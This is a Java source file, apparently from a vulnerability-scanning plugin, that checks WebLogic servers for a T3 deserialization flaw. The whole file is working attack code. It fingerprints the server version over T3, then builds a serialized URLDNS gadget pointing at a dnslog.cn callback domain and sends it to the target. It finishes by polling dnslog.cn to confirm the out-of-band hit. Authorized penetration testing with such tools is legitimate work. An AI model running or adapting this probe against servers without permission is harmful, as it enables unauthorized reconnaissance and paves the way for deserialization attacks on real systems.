package com.artplugin;

import com.artplugin.util.BytesOperation;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.URL;
import java.util.HashMap;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class T3Verify {
    public static String verify(String target, String callbackDomain, String pocName, String[] affectedVersions) throws Exception {
        URL u;
        try {
            u = new URL(target);
        }
        catch (Exception e) {
            return "\u76ee\u6807\u5730\u5740\u683c\u5f0f\u9519\u8bef\uff1a" + target;
        }
        String host = u.getHost();
        int port = u.getPort();
        if (port == -1) {
            return "\u65e0\u6cd5\u4ece\u76ee\u6807\u89e3\u6790\u7aef\u53e3\uff0c\u8bf7\u5728\u5730\u5740\u4e2d\u663e\u5f0f\u6307\u5b9a WebLogic \u7aef\u53e3\uff08\u5982 http://ip:7001/\uff09";
        }
        String version = getVersion(host, port, 5000);
        if (version.length() > 0 && affectedVersions != null && !isAffected(version, affectedVersions)) {
            return "\u4e0d\u9002\u7528\uff1a\u76ee\u6807 WebLogic \u7248\u672c " + version + " \u4e0d\u5728\u8be5 CVE \u5f71\u54cd\u8303\u56f4\uff0c\u672a\u53d1\u9001 OOB \u63a2\u9488";
        }
        String versionInfo = version.length() > 0 ? version : "\u672a\u77e5";
        String cookie = null;
        String domain = callbackDomain == null ? "" : callbackDomain.trim();
        boolean auto = false;
        if (domain.isEmpty()) {
            HttpURLConnection conn = (HttpURLConnection)new URL("http://www.dnslog.cn/getdomain.php").openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0");
            if (conn.getResponseCode() == 200) {
                String setCookie = conn.getHeaderField("Set-Cookie");
                if (setCookie != null && setCookie.contains("PHPSESSID=")) {
                    int i = setCookie.indexOf("PHPSESSID=");
                    int j = setCookie.indexOf(59, i);
                    cookie = setCookie.substring(i, j < 0 ? setCookie.length() : j);
                }
                domain = T3Verify.readBody(conn.getInputStream()).trim();
                auto = true;
            }
        }
        if (domain.isEmpty()) {
            return "\u672a\u786e\u8ba4\uff1a\u65e0\u6cd5\u8fde\u63a5 dnslog.cn \u4e14\u672a\u586b\u5199\u56de\u8fde\u57df\u540d\uff08\u76ee\u6807\u7248\u672c " + versionInfo + "\uff09";
        }
        String token = "art" + Long.toHexString(System.nanoTime());
        String oobUrl = "http://" + token + "." + domain + "/";
        byte[] dnsPayload = T3Verify.buildUrlDnsPayload(oobUrl);
        String hexPayload = BytesOperation.bytesToHexString(dnsPayload);
        System.out.println("[\u6df1\u5165\u9a8c\u8bc1] " + pocName + " \u76ee\u6807\u7248\u672c=" + versionInfo + " URLDNS=" + oobUrl);
        T3Protocol.sendPayload(host, port, hexPayload, 5000);
        if (auto) {
            for (int i = 0; i < 15; ++i) {
                Thread.sleep(1000L);
                String records = T3Verify.dnslogRecords(cookie);
                if (records == null || !records.contains(token)) continue;
                return "\u5df2\u9a8c\u8bc1\uff1a\u76ee\u6807 WebLogic " + versionInfo + " \u89e6\u53d1 T3 URLDNS \u56de\u8fde " + token + "." + domain + "\uff0c\u5b58\u5728\u53cd\u5e8f\u5217\u5316\u6f0f\u6d1e";
            }
            return "\u672a\u786e\u8ba4\uff1a\u5df2\u53d1\u9001 T3 URLDNS\uff08\u76ee\u6807\u7248\u672c " + versionInfo + "\uff09\uff0c15 \u79d2\u5185 DNSLog \u672a\u6536\u5230\u8bb0\u5f55\uff08URLDNS \u53ef\u80fd\u88ab\u62e6\u622a\u3001\u76ee\u6807\u4e0d\u51fa\u7f51\u6216\u6f0f\u6d1e\u5df2\u4fee\u590d\uff09";
        }
        return "OOB\u5df2\u53d1\u9001\uff1a\u8bf7\u5230 DNSLog \u5e73\u53f0\u786e\u8ba4\u662f\u5426\u51fa\u73b0\u8bb0\u5f55 " + token + "." + domain + "\uff08\u76ee\u6807\u7248\u672c " + versionInfo + "\uff09";
    }

    public static String getVersion(String host, int port, int timeout) {
        Socket socket = new Socket();
        try {
            socket.connect(new InetSocketAddress(host, port), timeout);
            socket.setSoTimeout(timeout);
            String header = "74332031322e322e310a41533a3235350a484c3a31390a4d533a31303030303030300a0a";
            socket.getOutputStream().write(BytesOperation.hexStringToBytes(header));
            socket.getOutputStream().flush();
            byte[] data = new byte[2048];
            int len = socket.getInputStream().read(data);
            if (len <= 0) {
                return "";
            }
            String response = new String(data, 0, len, "ISO-8859-1");
            Matcher matcher = Pattern.compile("(?i)HELO:([0-9][0-9.]*)").matcher(response);
            if (matcher.find()) {
                return matcher.group(1);
            }
            matcher = Pattern.compile("(\\d+\\.\\d+\\.\\d+(?:\\.\\d+)?)").matcher(response);
            if (matcher.find()) {
                return matcher.group(1);
            }
        }
        catch (Exception e) {
            System.out.println("[\u6df1\u5165\u9a8c\u8bc1] T3 \u7248\u672c\u83b7\u53d6\u5931\u8d25\uff1a" + e);
        }
        finally {
            try {
                socket.close();
            }
            catch (IOException iOException) {
                // empty catch block
            }
        }
        return "";
    }

    private static boolean isAffected(String version, String[] affectedVersions) {
        for (String v : affectedVersions) {
            if (version.equals(v) || version.startsWith(v + ".") || v.startsWith(version + ".")) {
                return true;
            }
        }
        return false;
    }

    private static byte[] buildUrlDnsPayload(String url) throws Exception {
        URL u = new URL(url);
        Field field = URL.class.getDeclaredField("hashCode");
        field.setAccessible(true);
        field.set(u, 0);
        HashMap<URL, String> map = new HashMap<URL, String>();
        map.put(u, url);
        field.set(u, -1);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(bos);
        oos.writeObject(map);
        oos.flush();
        oos.close();
        return bos.toByteArray();
    }

    private static String dnslogRecords(String cookie) {
        try {
            HttpURLConnection conn = (HttpURLConnection)new URL("http://www.dnslog.cn/getrecords.php").openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0");
            if (cookie != null) {
                conn.setRequestProperty("Cookie", cookie);
            }
            if (conn.getResponseCode() == 200) {
                return T3Verify.readBody(conn.getInputStream());
            }
        }
        catch (Exception exception) {
            // empty catch block
        }
        return null;
    }

    private static String readBody(InputStream in) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[1024];
        int n;
        while ((n = in.read(buf)) != -1) {
            bos.write(buf, 0, n);
        }
        return new String(bos.toByteArray(), "UTF-8");
    }
}
